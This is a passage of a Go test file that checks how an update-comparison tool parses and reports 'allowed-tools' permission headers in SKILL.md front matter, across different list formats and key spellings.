		wantUnreadableBothWays(t, baseMD, bad)
	}
	// A tab-only line before the first key is in no block.
	wantUnreadableBothWays(t, baseMD, "---\n\t\n"+strings.TrimPrefix(baseMD, "---\n"))
}

func TestCompareAllowedToolsValueIsAList(t *testing.T) {
	for hdr, want := range map[string]string{
		"allowed-tools:\n  - Read\n  - \"Bash(*)\"\n\n": "Read, Bash(*)",
		"allowed-tools:\n- Read\n- Bash(git add:*)\n":   "Read, Bash(git add:*)",
		"allowed-tools: [Read, 'Bash(*)']\n":            "Read, Bash(*)",
		"allowed-tools: Read, Bash(*)\n":                "Read, Bash(*)",
		"allowed-tools: Read Bash\n":                    "Read Bash",
	} {
		c, err := compareMD(t, baseMD, mdWith(hdr, "# Demo\n\nUse it well.\n"))
		if err != nil {
			t.Fatal(err)
		}
		if len(c.Items) != 1 || c.Items[0].Value != want {
			t.Errorf("%q: items = %+v, want value %q", hdr, c.Items, want)
		}
	}
}

// Ruling 10 (P41): the update compare names the tools of an allowed-tools
// header key however the agent reads it: any letter case, "_" for "-".
func TestCompareAllowedToolsKeySpellings(t *testing.T) {
	for _, key := range []string{"allowed-tools", "allowed_tools", "Allowed-Tools", "allowedTools", "ALLOWEDTOOLS"} {
		t.Run(key, func(t *testing.T) {
			from := map[string]string{"SKILL.md": mdWith("", "body\n")}
			to := map[string]string{"SKILL.md": mdWith(key+": Bash(*)\n", "body\n")}
			wantChanges(t, mustCompare(t, from, to),
				[]Change{{Kind: ChangeNewSetting, Key: key, Value: "Bash(*)"}}, false)
			from = map[string]string{"SKILL.md": mdWith(key+": Read\n", "body\n")}
			wantChanges(t, mustCompare(t, from, to),
				[]Change{{Kind: ChangeChangedSetting, Key: key, Value: "Bash(*)"}}, false)
		})
	}
	// Another key keeps no value.
	from := map[string]string{"SKILL.md": mdWith("", "body\n")}
	for _, key := range []string{"allowed-tool", "tools", "hooks"} {
		to := map[string]string{"SKILL.md": mdWith(key+": Bash(*)\n", "body\n")}
		wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeNewSetting, Key: key}}, false)
	}
}
